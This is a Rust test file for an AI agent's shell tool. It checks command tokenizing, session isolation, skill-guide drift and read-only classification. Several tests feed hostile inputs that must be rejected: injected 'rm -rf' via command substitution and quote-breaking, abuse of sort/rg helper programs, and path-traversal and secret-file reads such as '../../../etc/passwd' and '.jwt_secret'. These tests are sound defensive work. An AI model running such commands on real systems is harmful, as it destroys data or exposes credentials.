        //    and NOT be misclassified as pre-submission `Rejected`.
        for (cmd, expected_err) in [
            (
                "neomind connector test b-1",
                "Invalid broker configuration: empty host",
            ),
            (
                "neomind extension market-install bogus",
                "Extension not found: 404 Not Found",
            ),
        ] {
            let out = tool.execute(json!({"command": cmd})).await.unwrap();
            assert_eq!(
                out.data["exit_code"], 1,
                "HTTP 200 embedded success:false must return non-zero exit_code for `{cmd}`: {}",
                out.data
            );
            assert!(
                !effective_success("shell", &out),
                "effective_success must be false for `{cmd}`"
            );
            assert!(
                !outcome_is_pre_submission_rejection("shell", &Ok(out.clone())),
                "server-side HTTP 200 business failure must NOT be misclassified as Rejected: {}",
                out.data
            );
            let stderr = out.data["stderr"].as_str().unwrap_or("");
            assert!(
                stderr.contains(expected_err),
                "stderr must carry real business error `{expected_err}`, got: {stderr}"
            );
        }

        server.abort();
    }

    #[serial_test::serial]
    #[tokio::test]
    async fn l2_multi_session_domain_index_isolation_in_same_process() {
        let (base_url, server) = spawn_mock_api_server().await;
        let _env = ApiBaseEnvGuard::set(&base_url);

        // One shared registry (mirrors long-running server / SessionManager).
        let shared_registry = ToolRegistryBuilder::new()
            .with_shell_tool(Some(enabled_shell_config()))
            .build();

        let session_a = shared_registry.for_chat_session("session-a");
        let session_b = shared_registry.for_chat_session("session-b");

        let shell_a = session_a.get("shell").expect("shell in session A");
        let shell_b = session_b.get("shell").expect("shell in session B");

        // Session A: call 1 gets domain_index, call 2 does not.
        let a1 = shell_a
            .execute(json!({"command": "neomind dashboard get dash-1"}))
            .await
            .unwrap();
        assert!(
            a1.data["domain_index"].is_string(),
            "Session A first call must receive domain_index"
        );
        let a2 = shell_a
            .execute(json!({"command": "neomind rule get rule-1"}))
            .await
            .unwrap();
        assert!(
            a2.data.get("domain_index").is_none(),
            "Session A second call must not repeat domain_index"
        );

        // Session B (same process, started after Session A): call 1 MUST STILL
        // receive domain_index — proving no process-global static leakage.
        let b1 = shell_b
            .execute(json!({"command": "neomind dashboard get dash-1"}))
            .await
            .unwrap();
        assert!(
            b1.data["domain_index"].is_string(),
            "Session B first call must receive domain_index independently of Session A"
        );
        let b2 = shell_b
            .execute(json!({"command": "neomind rule get rule-1"}))
            .await
            .unwrap();
        assert!(
            b2.data.get("domain_index").is_none(),
            "Session B second call must not repeat domain_index"
        );

        // Clearing history resets Session A's injection state without affecting Session B.
        session_a.reset_session_state();
        let a3 = shell_a
            .execute(json!({"command": "neomind agent get agent-1"}))
            .await
            .unwrap();
        assert!(
            a3.data["domain_index"].is_string(),
            "Session A after reset_session_state must receive domain_index again"
        );
        let b3 = shell_b
            .execute(json!({"command": "neomind agent get agent-1"}))
            .await
            .unwrap();
        assert!(
            b3.data.get("domain_index").is_none(),
            "Resetting Session A must not affect Session B"
        );

        server.abort();
    }

    /// P2-3 Anti-Drift Scanner: every `neomind <domain> <subcommand>` referenced
    /// in `DOMAIN_INDEX` and in ALL builtin skill guides (`skills/builtins/*.md`,
    /// both command examples and YAML `tool_target`) must resolve to a real
    /// clap subcommand in `neomind_cli_ops::dispatch::commands::Args`.
    #[test]
    fn anti_drift_scanner_builtin_skills_and_domain_index_match_clap_tree() {
        use clap::CommandFactory;
        use std::collections::{BTreeMap, BTreeSet};

        let root = neomind_cli_ops::dispatch::commands::Args::command();
        // Map domain name -> set of valid subcommand names + aliases (empty set
        // for leaf top-level commands like `health`).
        let mut domain_subcommands: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
        for sub in root.get_subcommands() {
            let mut names = BTreeSet::new();
            for child in sub.get_subcommands() {
                names.insert(child.get_name().to_string());
                for alias in child.get_all_aliases() {
                    names.insert(alias.to_string());
                }
            }
            domain_subcommands.insert(sub.get_name().to_string(), names);
        }

        let mut failures: Vec<String> = Vec::new();

        // 1) Scan `DOMAIN_INDEX` bullet lines (`- <domain>: verb1 verb2 ...`).
        for line in DOMAIN_INDEX.lines() {
            let Some(rest) = line.trim().strip_prefix("- ") else {
                continue;
            };
            let Some((domain, body)) = rest.split_once(':') else {
                continue;
            };
            let domain = domain.trim();
            let Some(valid) = domain_subcommands.get(domain) else {
                failures.push(format!("DOMAIN_INDEX: unknown domain `{domain}`"));
                continue;
            };
            // Stop before parenthetical prose notes.
            let verbs_part = body.split('(').next().unwrap_or(body);
            for tok in verbs_part.split_whitespace() {
                // Skip placeholder args like `<ID>`, `<CMD>`, `<active|paused>`.
                if tok.starts_with('<') || tok.starts_with('[') || tok.starts_with('-') {
                    continue;
                }
                if !valid.contains(tok) {
                    failures.push(format!(
                        "DOMAIN_INDEX: `neomind {domain} {tok}` does not exist in Args::command()"
                    ));
                }
            }
        }

        // 2) Scan every builtin skill `.md` file under `src/skills/builtins/`.
        //    Inspects YAML `tool_target` entries, fenced code blocks, and inline
        //    backtick code spans so prose words after `` `neomind settings` ``
        //    are never misread as subcommands.
        let builtins_dir =
            std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src/skills/builtins");
        let mut md_paths: Vec<std::path::PathBuf> = std::fs::read_dir(&builtins_dir)
            .expect("read src/skills/builtins")
            .filter_map(|e| e.ok().map(|e| e.path()))
            .filter(|p| p.extension().and_then(|e| e.to_str()) == Some("md"))
            .collect();
        md_paths.sort();
        assert!(
            !md_paths.is_empty(),
            "expected builtin skill markdown files in {}",
            builtins_dir.display()
        );

        let is_cli_ident = |s: &str| {
            !s.is_empty()
                && s.bytes()
                    .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
                && s.as_bytes()[0].is_ascii_lowercase()
        };

        let check_code_snippet = |snippet: &str,
                                  file: &str,
                                  line_no: usize,
                                  domain_subcommands: &BTreeMap<String, BTreeSet<String>>,
                                  failures: &mut Vec<String>| {
            let mut search_from = 0usize;
            while let Some(rel) = snippet[search_from..].find("neomind ") {
                let pos = search_from + rel;
                search_from = pos + "neomind ".len();
                if pos > 0 {
                    let prev = snippet.as_bytes()[pos - 1];
                    if prev.is_ascii_alphanumeric() || prev == b'_' || prev == b'-' {
                        continue;
                    }
                }
                let after = &snippet[pos + "neomind ".len()..];
                let mut tokens = after.split_whitespace();
                let Some(raw_dom) = tokens.next() else {
                    continue;
                };
                let dom = raw_dom.trim_matches(|c: char| {
                    matches!(c, '"' | '\'' | '(' | ')' | ',' | '.' | ':' | ';' | '|')
                });
                let Some(valid) = domain_subcommands.get(dom) else {
                    continue;
                };
                if valid.is_empty() {
                    continue;
                }
                let Some(raw_sub) = tokens.next() else {
                    continue;
                };
                let sub = raw_sub.trim_matches(|c: char| {
                    matches!(c, '"' | '\'' | '(' | ')' | ',' | '.' | ':' | ';' | '|')
                });
                if !is_cli_ident(sub) {
                    continue;
                }
                if !valid.contains(sub) {
                    failures.push(format!(
                        "{file}:{line_no} `neomind {dom} {sub}` does not exist in Args::command()"
                    ));
                }
            }
        };

        for path in md_paths {
            let file = path
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("unknown");
            let content = std::fs::read_to_string(&path).expect("read builtin skill");

            let mut in_frontmatter = false;
            let mut in_code_fence = false;
            let mut current_tool: Option<String> = None;
            for (idx, raw_line) in content.lines().enumerate() {
                let line_no = idx + 1;
                let trimmed = raw_line.trim();
                if idx == 0 && trimmed == "---" {
                    in_frontmatter = true;
                    continue;
                }
                if in_frontmatter {
                    if trimmed == "---" {
                        in_frontmatter = false;
                        continue;
                    }
                    if let Some(t) = trimmed.strip_prefix("- tool:") {
                        current_tool = Some(t.trim().to_string());
                    } else if let Some(rest) = trimmed.strip_prefix("actions:")
                        && let Some(domain) = current_tool.as_deref()
                        && let Some(valid) = domain_subcommands.get(domain)
                    {
                        let list = rest.trim().trim_start_matches('[').trim_end_matches(']');
                        for act in list.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                            if !valid.contains(act) {
                                failures.push(format!(
                                            "{file}:{line_no} tool_target `{domain}` action `{act}` does not exist in Args::command()"
                                        ));
                            }
                        }
                    }
                    continue;
                }

                if trimmed.starts_with("```") {
                    in_code_fence = !in_code_fence;
                    continue;
                }

                if in_code_fence {
                    let code_part = raw_line.split('#').next().unwrap_or(raw_line);
                    check_code_snippet(
                        code_part,
                        file,
                        line_no,
                        &domain_subcommands,
                        &mut failures,
                    );
                    continue;
                }

                // Skip explicit negative examples documenting non-existent commands.
                if raw_line.contains("do NOT exist") || raw_line.contains("does NOT exist") {
                    continue;
                }

                // Scan inline backtick code spans: `neomind <domain> <subcommand> ...`
                let mut rest = raw_line;
                while let Some(open) = rest.find('`') {
                    let after_open = &rest[open + 1..];
                    let Some(close) = after_open.find('`') else {
                        break;
                    };
                    let span = &after_open[..close];
                    check_code_snippet(span, file, line_no, &domain_subcommands, &mut failures);
                    rest = &after_open[close + 1..];
                }
            }
        }

        assert!(
            failures.is_empty(),
            "Anti-drift scanner found {} stale CLI reference(s):\n{}",
            failures.len(),
            failures.join("\n")
        );
    }

    #[test]
    fn shell_command_param_pipe_description_matches_capability_index() {
        let params = ShellTool::new(ShellConfig::default()).parameters();
        let cmd_desc = params["properties"]["command"]["description"]
            .as_str()
            .unwrap();
        assert!(
            cmd_desc.contains("built-in filter flags") && cmd_desc.contains("native host commands"),
            "shell command param description must unify pipe rules with capability_index: {cmd_desc}"
        );
    }

    #[test]
    fn tokenize_neomind_command_handles_posix_line_continuations() {
        let cmd = "neomind agent create \\\n  --name \"仓库哨兵\" \\\n--schedule-type event \\\r\n  --no-tools";
        let tokens = tokenize_neomind_command(cmd).expect("tokenize multiline");
        assert_eq!(
            tokens,
            vec![
                "neomind",
                "agent",
                "create",
                "--name",
                "仓库哨兵",
                "--schedule-type",
                "event",
                "--no-tools",
            ]
        );
    }

    #[test]
    fn tokenize_neomind_command_quotes_bare_rule_operators_without_swallowing_real_redirects() {
        assert_eq!(
            tokenize_neomind_command(
                "neomind rule create --name temp_high --trigger-device s1 --metric temp_c --operator > --threshold 30"
            )
            .unwrap(),
            vec![
                "neomind",
                "rule",
                "create",
                "--name",
                "temp_high",
                "--trigger-device",
                "s1",
                "--metric",
                "temp_c",
                "--operator",
                ">",
                "--threshold",
                "30"
            ]
        );
        assert_eq!(
            tokenize_neomind_command("neomind rule create --operator=>= --threshold 8").unwrap(),
            vec![
                "neomind",
                "rule",
                "create",
                "--operator=>=",
                "--threshold",
                "8"
            ]
        );
        assert!(
            tokenize_neomind_command("neomind rule create --operator >file").is_err(),
            "attached redirection target must still be rejected as shell construct"
        );
        assert!(
            tokenize_neomind_command("neomind device list > /tmp/out").is_err(),
            "real shell redirection must still be rejected as shell construct"
        );
    }

    #[test]
    fn recovery_hint_catches_bare_system_info_and_channel_list_subcommands() {
        let sys_hint =
            ShellTool::recovery_hint("neomind system-info", "", "error: unrecognized subcommand")
                .expect("system-info hint");
        assert!(sys_hint.contains("neomind system info"));
        assert!(sys_hint.contains("neomind device list"));

        let ch_hint =
            ShellTool::recovery_hint("neomind channel-list", "", "error: unrecognized subcommand")
                .expect("channel-list hint");
        assert!(ch_hint.contains("neomind message channel-list"));
    }

    #[test]
    fn tokenize_neomind_command_preserves_quotes_in_equals_inline_json() {
        let cmd = r#"neomind dashboard add-components dash-1 --params={"components":[{"id":"gauge-1","type":"gauge"}]}"#;
        let argv = tokenize_neomind_command(cmd).expect("inline = json must tokenize");
        assert_eq!(
            argv,
            vec![
                "neomind",
                "dashboard",
                "add-components",
                "dash-1",
                "--params",
                r#"{"components":[{"id":"gauge-1","type":"gauge"}]}"#,
            ]
        );
    }

    #[tokio::test]
    async fn duplicate_identical_json_allowed_and_deduped_for_config_and_set() {
        let cfg_args = json!({
            "command": "neomind message channel-create --name alerts --type webhook --config '{\"url\":\"http://127.0.0.1:9999\"}'",
            "params": {"url": "http://127.0.0.1:9999"}
        });
        validate_extension_params_sources(&cfg_args)
            .expect("identical --config and shell params must be allowed");

        let set_args = json!({
            "command": "neomind dashboard update-component d1 --component-id c1 --params '{\"title\":\"Battery\"}'",
            "params": {"title": "Battery"}
        });
        validate_extension_params_sources(&set_args)
            .expect("identical --params alias for --set and shell params must be allowed");

        let ctx = extension_invoke_host_context_from_args(&set_args).expect("host ctx");
        let argv = vec![
            "neomind".into(),
            "dashboard".into(),
            "update-component".into(),
            "d1".into(),
            "--component-id".into(),
            "c1".into(),
            "--params".into(),
            r#"{"title":"Battery"}"#.into(),
        ];
        let out = neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
            inject_structured_json_argv(argv)
        })
        .await
        .expect("dedup update-component inject");
        assert_eq!(out.iter().filter(|t| *t == "--params").count(), 0);
        assert_eq!(out.iter().filter(|t| *t == "--set").count(), 1);
    }

    #[cfg(unix)]
    #[test]
    fn test_resolve_unix_shell_disables_login_on_linux_and_keeps_on_macos() {
        use super::resolve_unix_shell;

        // Linux disables `-l` so `/etc/profile` cannot overwrite PATH or fire
        // login-only hooks (e.g. `amixer set Master 70%`).
        assert_eq!(
            resolve_unix_shell(Some("/bin/bash"), true, |_| true),
            ("/bin/bash".to_string(), false)
        );
        // macOS retains `-l` for valid user shells.
        assert_eq!(
            resolve_unix_shell(Some(" /bin/zsh "), false, |_| true),
            ("/bin/zsh".to_string(), true)
        );
        // Empty, missing, or stub shells fall back to `/bin/sh` without `-l`.
        assert_eq!(
            resolve_unix_shell(None, false, |_| true),
            ("/bin/sh".to_string(), false)
        );
        assert_eq!(
            resolve_unix_shell(Some(""), false, |_| true),
            ("/bin/sh".to_string(), false)
        );
        assert_eq!(
            resolve_unix_shell(Some("/usr/sbin/nologin"), false, |_| true),
            ("/bin/sh".to_string(), false)
        );
        assert_eq!(
            resolve_unix_shell(Some("/bin/false"), false, |_| true),
            ("/bin/sh".to_string(), false)
        );
        assert_eq!(
            resolve_unix_shell(Some("/nonexistent/shell"), false, |_| false),
            ("/bin/sh".to_string(), false)
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_posix_single_quote_and_login_path_wrap() {
        use super::{posix_single_quote, wrap_login_command_with_path};
        use std::os::unix::fs::PermissionsExt;

        let tricky = "/tmp/my 'dir' $HOME";
        assert_eq!(posix_single_quote(tricky), "'/tmp/my '\\''dir'\\'' $HOME'");

        let tmp = tempfile::tempdir().unwrap();
        let bin_dir = tmp.path().join("bin 'quoted' $x");
        std::fs::create_dir_all(&bin_dir).unwrap();
        let fake_neomind = bin_dir.join("fake-neomind-probe");
        std::fs::write(&fake_neomind, "#!/bin/sh\necho \"probe-ok:$1\"\nexit 42\n").unwrap();
        let mut perms = std::fs::metadata(&fake_neomind).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&fake_neomind, perms).unwrap();

        // Simulate a login profile resetting PATH right before the wrapped command runs.
        let inner = wrap_login_command_with_path(
            "fake-neomind-probe hello",
            &bin_dir.display().to_string(),
        );
        let script = format!("export PATH=\"/usr/bin:/bin\"\n{}", inner);
        let output = std::process::Command::new("/bin/sh")
            .arg("-c")
            .arg(script)
            .output()
            .unwrap();
        assert_eq!(output.status.code(), Some(42));
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim(),
            "probe-ok:hello"
        );
    }

    #[test]
    fn classify_shell_recognizes_proven_readonly_host_pipelines_and_rejects_writes() {
        assert!(is_proven_readonly_host_shell(
            "find /tmp/foo -type f -name '*.jpg' 2>/dev/null | wc -l"
        ));
        assert!(is_proven_readonly_host_shell("ls -la /tmp && df -h"));
        assert!(is_proven_readonly_host_shell(
            "neomind device history 9999 2>/dev/null | grep image"
        ));
        assert!(is_proven_readonly_host_shell(
            "unzip -l /tmp/archive.zip | head -20"
        ));

        assert!(!is_proven_readonly_host_shell(
            "find /tmp/foo -type f -delete"
        ));
        assert!(!is_proven_readonly_host_shell(
            "find /tmp/foo -exec rm {} +"
        ));
        assert!(!is_proven_readonly_host_shell(
            "unzip -o /tmp/archive.zip -d /tmp/out"
        ));
        assert!(!is_proven_readonly_host_shell("cat /tmp/a > /tmp/b"));
        assert!(!is_proven_readonly_host_shell("echo \"$(rm -rf /tmp/x)\""));
        assert!(!is_proven_readonly_host_shell("sort -o /tmp/out /tmp/in"));
        assert!(!is_proven_readonly_host_shell("sort -uo /tmp/out /tmp/in"));
        assert!(!is_proven_readonly_host_shell(
            "sort --compress-program=/tmp/evil.sh /tmp/in"
        ));
        assert!(!is_proven_readonly_host_shell("uniq /tmp/in /tmp/out"));
        assert!(is_proven_readonly_host_shell("uniq -c /tmp/in"));
        assert!(!is_proven_readonly_host_shell(
            "unzip /tmp/archive.zip -x -l"
        ));
        assert!(!is_proven_readonly_host_shell(
            "rg --pre /tmp/mutate.sh pat /tmp/file"
        ));
        assert!(!is_proven_readonly_host_shell("date -s 12:00:00"));
        assert!(!is_proven_readonly_host_shell("date -us2026-01-01"));
        assert!(!is_proven_readonly_host_shell("date --se=2026-01-01"));
        assert!(!is_proven_readonly_host_shell("date -f \"+%Y\" \"+2026\""));
        assert!(is_proven_readonly_host_shell("date +%Y-%m-%d"));
        assert!(!is_proven_readonly_host_shell("./ls /tmp"));
        assert!(!is_proven_readonly_host_shell("/bin/../../tmp/ls /tmp"));
        assert!(!is_proven_readonly_host_shell(
            "ls $'\\''; rm -rf /tmp/x #'"
        ));
        assert!(!is_proven_readonly_host_shell(
            "sort --out=/tmp/pwn /tmp/in"
        ));
        assert!(!is_proven_readonly_host_shell(
            "sort --compress=/tmp/evil /tmp/in"
        ));
        assert!(!is_proven_readonly_host_shell(
            "sort --co=/tmp/evil /tmp/in"
        ));
        assert!(!is_proven_readonly_host_shell(
            "unzip -P -l /tmp/archive.zip"
        ));
        assert!(!is_proven_readonly_host_shell(
            "unzip -I -l /tmp/archive.zip"
        ));
        assert!(!is_proven_readonly_host_shell("date --s=2026-01-01"));
        assert!(!is_proven_readonly_host_shell("date -f \"-j\" \"+2026\""));
        assert!(!is_proven_readonly_host_shell("uniq /tmp/in -out"));
        assert!(!is_proven_readonly_host_shell("find /tmp -{delete,print}"));
        assert!(!is_proven_readonly_host_shell("uniq /tmp/{in,out}"));
        assert!(is_proven_readonly_host_shell("grep \"a;b\" /tmp/f"));
        assert!(ShellTool::resolve_shell_data_dir().is_absolute());

        assert!(!is_proven_readonly_host_shell_args(&serde_json::json!({
            "command": "neomind device list",
            "params": { "k": "v" }
        })));
        assert!(is_proven_readonly_host_shell_args(&serde_json::json!({
            "command": "find /tmp/foo -type f | wc -l"
        })));

        // Proven read-only host commands & pipelines classify as read_query at classify time,
        // while mutating or shell-scripted host commands remain non-read_only.
        assert!(classify_shell_capability("echo hello-world").read_only);
        assert!(classify_shell_capability("find /tmp/foo -type f | wc -l").read_only);
        assert!(classify_shell_capability("neomind device list | grep foo").read_only);
        assert!(classify_shell_capability("vm_stat").read_only);
        assert!(!classify_shell_capability("ifconfig en0 down").read_only);
        assert!(!classify_shell_capability("sh -c 'rm -rf /tmp/x'").read_only);
        assert!(!classify_shell_capability("find /tmp/foo -delete").read_only);
        assert!(!classify_shell_capability("neomind device delete d1 | head -5").read_only);
    }

    #[cfg(unix)]
    #[test]
    fn space_free_dir_symlink_rewrites_whitespace_paths_only() {
        let plain = std::path::Path::new("/tmp/neomind_plain_dir");
        assert_eq!(
            ShellTool::space_free_dir_symlink(plain, "neomind-data"),
            plain
        );

        let tmp = tempfile::tempdir().unwrap();
        let spaced = tmp.path().join("Application Support").join("NeoMind Data");
        std::fs::create_dir_all(&spaced).unwrap();
        let linked = ShellTool::space_free_dir_symlink(&spaced, "neomind-data");
        assert!(
            !linked.to_string_lossy().contains(' '),
            "symlink path must not contain whitespace: {}",
            linked.display()
        );
        assert_eq!(std::fs::read_link(&linked).unwrap(), spaced);
        let _ = std::fs::remove_file(&linked);
        if let Some(parent) = linked.parent() {
            let _ = std::fs::remove_dir(parent);
        }

        // Non-space argument after existing-extension file path must not trigger split-path false positive.
        assert!(
            subprocess_split_path_hint(
                "python3 /app/script.py status",
                "python3: can't open file '/app/script.py': [Errno 2] No such file or directory"
            )
            .is_none()
        );
    }

    #[test]
    fn skill_id_and_nested_subcommand_auto_correct_and_preserve_unknown_domain_hint() {
        let (dom, sub, note) =
            ShellTool::resolve_skill_or_nested_subcommand("rule-management").expect("skill ID map");
        assert_eq!(dom, "rule");
        assert_eq!(sub, None);
        assert!(note.contains("neomind rule"), "{note}");

        let (dom, sub, note) =
            ShellTool::resolve_skill_or_nested_subcommand("dashboard-management")
                .expect("dashboard skill ID map");
        assert_eq!(dom, "dashboard");
        assert_eq!(sub, None);
        assert!(note.contains("neomind dashboard"), "{note}");

        let (dom, sub, note) =
            ShellTool::resolve_skill_or_nested_subcommand("channel-list").expect("nested map");
        assert_eq!(dom, "message");
        assert_eq!(sub.as_deref(), Some("channel-list"));
        assert!(note.contains("neomind message channel-list"), "{note}");

        let recovery = ShellTool::recovery_hint(
            "neomind rule-management list",
            "",
            "error: unrecognized subcommand 'rule-management'",
        )
        .expect("recovery hint");
        assert!(recovery.contains("neomind rule"), "{recovery}");

        let missing_id = ShellTool::recovery_hint(
            "neomind dashboard add-components",
            "",
            "error: the following required arguments were not provided:\n  <ID>",
        )
        .expect("missing ID recovery");
        assert!(missing_id.starts_with("ID is a positional argument"));
        assert!(
            missing_id.contains("components") || missing_id.contains("Contract"),
            "{missing_id}"
        );

        let angle = tokenize_neomind_command("neomind dashboard add-components <dashboard_id>")
            .unwrap_err();
        assert!(angle.starts_with("shell construct outside quotes"));
        assert!(angle.contains("<ID>"), "{angle}");

        let ws_hint = subprocess_missing_path_hint(
            "cd /workspace && python3 calc_crc.py",
            "sh: cd: /workspace: No such file or directory",
            std::path::Path::new("/tmp/fake-data"),
        )
        .expect("workspace hint");
        assert!(ws_hint.contains("$NEOMIND_DATA_DIR"), "{ws_hint}");

        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("calc_crc.py"), "print(1)\n").unwrap();
        let rel_hint = subprocess_missing_path_hint(
            "python3 calc_crc.py",
            "python3: can't open file 'calc_crc.py': [Errno 2] No such file or directory",
            tmp.path(),
        )
        .expect("data_dir relative hint");
        assert!(rel_hint.contains("calc_crc.py"), "{rel_hint}");
        assert!(
            rel_hint.contains("$NEOMIND_DATA_DIR/calc_crc.py"),
            "{rel_hint}"
        );

        // Security & specificity guards for `subprocess_missing_path_hint`:
        std::fs::write(tmp.path().join(".jwt_secret"), "secret").unwrap();
        std::fs::write(tmp.path().join("telemetry.redb"), "db").unwrap();
        assert!(
            subprocess_missing_path_hint(
                "cat .jwt_secret",
                "cat: .jwt_secret: No such file or directory",
                tmp.path()
            )
            .is_none()
        );
        assert!(
            subprocess_missing_path_hint(
                "ls telemetry.redb",
                "ls: telemetry.redb: No such file or directory",
                tmp.path()
            )
            .is_none()
        );
        assert!(
            subprocess_missing_path_hint(
                "cat ../../../etc/passwd",
                "cat: ../../../etc/passwd: No such file or directory",
                tmp.path()
            )
            .is_none()
        );
        assert!(
            subprocess_missing_path_hint(
                "python3 calc_crc.py /missing/input.csv",
                "No such file or directory: '/missing/input.csv'",
                tmp.path()
            )
            .is_none()
        );
        assert!(
            subprocess_missing_path_hint(
                "ls /workspace_backup",
                "ls: /workspace_backup: No such file or directory",
                tmp.path()
            )
            .is_none()
        );

        // Every CLI-backed builtin skill ID resolves to a valid domain when misused as CLI domain.
        let reg = crate::skills::SkillRegistry::load_all(None);
        for sk in reg.list() {
            if sk.metadata.id == "host-ops" {
                continue;
            }
            assert!(
                ShellTool::resolve_skill_or_nested_subcommand(&sk.metadata.id).is_some(),
                "builtin skill ID '{}' missing from resolve_skill_or_nested_subcommand",
                sk.metadata.id
            );
        }
    }

    #[tokio::test]
    async fn dispatch_in_process_handles_multitoken_skill_ids_flags_and_placeholders() {
        let tool = ShellTool::new(ShellConfig::default());
        let timeout = std::time::Duration::from_secs(5);

        let skill_err = tool
            .dispatch_in_process(
                "neomind rule-management list",
                Some(std::path::Path::new(".")),
                timeout,
            )
            .await
            .expect("rule-management list dispatched in-process");
        assert_eq!(skill_err.exit_code, Some(2));
        let uh = skill_err
            .usage_hint
            .expect("usage_hint required for multi-token skill ID");
        assert!(uh.contains("neomind rule"), "{uh}");

        let push_err = tool
            .dispatch_in_process(
                "neomind data-push-management create",
                Some(std::path::Path::new(".")),
                timeout,
            )
            .await
            .expect("data-push-management create dispatched in-process");
        assert_eq!(push_err.exit_code, Some(2));
        assert!(push_err.usage_hint.unwrap().contains("neomind push"));

        let flag_err = tool
            .dispatch_in_process("neomind --bogus", Some(std::path::Path::new(".")), timeout)
            .await
            .expect("--bogus dispatched in-process");
        assert_eq!(flag_err.exit_code, Some(2));
        assert!(
            flag_err
                .usage_hint
                .as_deref()
                .is_none_or(|h| !h.contains("Unknown domain `--bogus`")),
            "{:?}",
            flag_err.usage_hint
        );

        let placeholder_err = tool
            .dispatch_in_process(
                "neomind dashboard add-components <dashboard_id>",
                Some(std::path::Path::new(".")),
                timeout,
            )
            .await
            .expect("bare <placeholder> command intercepted cleanly without /bin/sh");
        assert_eq!(placeholder_err.exit_code, Some(2));
        assert!(
            placeholder_err
                .stderr
                .contains("angle-bracket placeholders")
        );
    }

    #[test]
    fn classify_shell_allows_readonly_network_diagnostics_and_rejects_mutations() {
        assert!(is_proven_readonly_host_shell("ip -br addr && ip neigh"));
        assert!(is_proven_readonly_host_shell("ss -tlnp"));
        assert!(is_proven_readonly_host_shell("ping -c 3 192.168.93.1"));
        assert!(is_proven_readonly_host_shell(
            "timeout 10 ping -c 1 192.168.93.1"
        ));
        assert!(is_proven_readonly_host_shell("stdbuf -oL ls -la /tmp"));
        assert!(is_proven_readonly_host_shell("sed -n '1,5p' /tmp/a.log"));

        assert!(!is_proven_readonly_host_shell("ip link set eth0 down"));
        assert!(!is_proven_readonly_host_shell(
            "ip addr add 10.0.0.2/24 dev eth0"
        ));
        assert!(!is_proven_readonly_host_shell("sed -i 's/a/b/g' /tmp/a"));
        assert!(!is_proven_readonly_host_shell("sed -ni 's/a/b/p' /tmp/a"));
        assert!(!is_proven_readonly_host_shell("timeout 5 rm -rf /tmp/x"));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn execute_command_preserves_partial_output_on_timeout_and_streams_live() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 1,
            max_output_chars: 10000,
        });
        let chunks = std::sync::Arc::new(std::sync::Mutex::new(Vec::<(String, String)>::new()));
        let chunks_sink = std::sync::Arc::clone(&chunks);
        let sink: LiveOutputCallback = std::sync::Arc::new(move |stream, chunk| {
            chunks_sink
                .lock()
                .unwrap()
                .push((stream.to_string(), chunk.to_string()));
        });

        let out = with_live_output_sink(sink, async {
            tool.execute_command(
                "sh -c 'echo PARTIAL_LINE_1; sleep 5'",
                None,
                std::time::Duration::from_secs(1),
            )
            .await
        })
        .await
        .expect("timed out command still returns CommandOutput");

        assert!(out.timed_out, "expected timed_out=true");
        assert!(out.exit_code.is_none());
        assert!(
            out.stdout.contains("PARTIAL_LINE_1"),
            "partial stdout must survive timeout, got: {:?}",
            out.stdout
        );
        assert!(
            out.stderr.contains("Command timed out"),
            "stderr should note timeout, got: {:?}",
            out.stderr
        );
        let captured = chunks.lock().unwrap();
        let joined: String = captured
            .iter()
            .filter(|(s, _)| s == "stdout")
            .map(|(_, c)| c.as_str())
            .collect();
        assert!(
            joined.contains("PARTIAL_LINE_1"),
            "live sink should receive chunk before timeout exit, got: {joined:?}"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn soft_handoff_keeps_shell_schema_static_and_supports_legacy_task_fallback() {
        let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
            std::time::Duration::from_millis(250),
            std::time::Duration::from_secs(15),
        ));
        let base = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 5,
            max_output_chars: 10000,
        });
        base.set_task_manager(std::sync::Arc::clone(&tm));
        let tool = base.for_chat_session("sess-bg-test");

        let task_base = crate::toolkit::TaskTool::with_max_output_chars(10000);
        task_base.set_task_manager(std::sync::Arc::clone(&tm));
        let task_tool = task_base.for_chat_session("sess-bg-test");

        // Before any background task, schema has only the 5 standard fields and required=["command"].
        let initial_schema = tool.parameters();
        assert_eq!(initial_schema["properties"].as_object().unwrap().len(), 5);
        assert!(initial_schema["properties"].get("task_id").is_none());
        assert_eq!(initial_schema["required"], serde_json::json!(["command"]));

        // Capability classification for task actions is always ReadOnly.
        let cap = classify_shell_capability_with_args(
            "",
            &serde_json::json!({ "task_id": "t1", "task_action": "wait" }),
        );
        assert_eq!(
            cap.retry_policy,
            crate::agent::task_continuity::RetryPolicy::AlwaysSafe
        );

        // Execute a command exceeding the 250ms soft handoff threshold.
        let handoff = tool
            .execute(serde_json::json!({
                "command": "sh -c 'echo STEP_1; sleep 0.7; echo STEP_2'",
                "timeout": 5
            }))
            .await
            .expect("soft handoff should succeed");
        assert!(handoff.success);
        assert_eq!(handoff.data["status"], "running");
        assert_eq!(handoff.data["completed"], false);
        assert_eq!(handoff.data["background"], true);
        let task_id = handoff.data["task_id"].as_str().unwrap().to_string();
        assert_eq!(task_id, "t1");

        // While background task exists, shell schema MUST remain strictly 5 fields.
        let active_schema = tool.parameters();
        assert_eq!(active_schema["properties"].as_object().unwrap().len(), 5);
        assert!(active_schema["properties"].get("task_id").is_none());
        assert!(active_schema["properties"].get("task_action").is_none());
        assert_eq!(active_schema["required"], serde_json::json!(["command"]));

        // TaskTool inspects and waits cleanly.
        let listed = task_tool
            .execute(serde_json::json!({ "action": "list" }))
            .await
            .expect("task list should succeed");
        assert_eq!(listed.data["running_count"], 1);

        // Wait via dedicated TaskTool (or legacy ShellTool task_action=wait fallback).
        let waited = task_tool
            .execute(serde_json::json!({
                "action": "wait",
                "task_id": task_id,
                "wait_seconds": 5
            }))
            .await
            .expect("task wait should succeed");
        assert_eq!(waited.data["status"], "completed");
        assert_eq!(waited.data["exit_code"], 0);
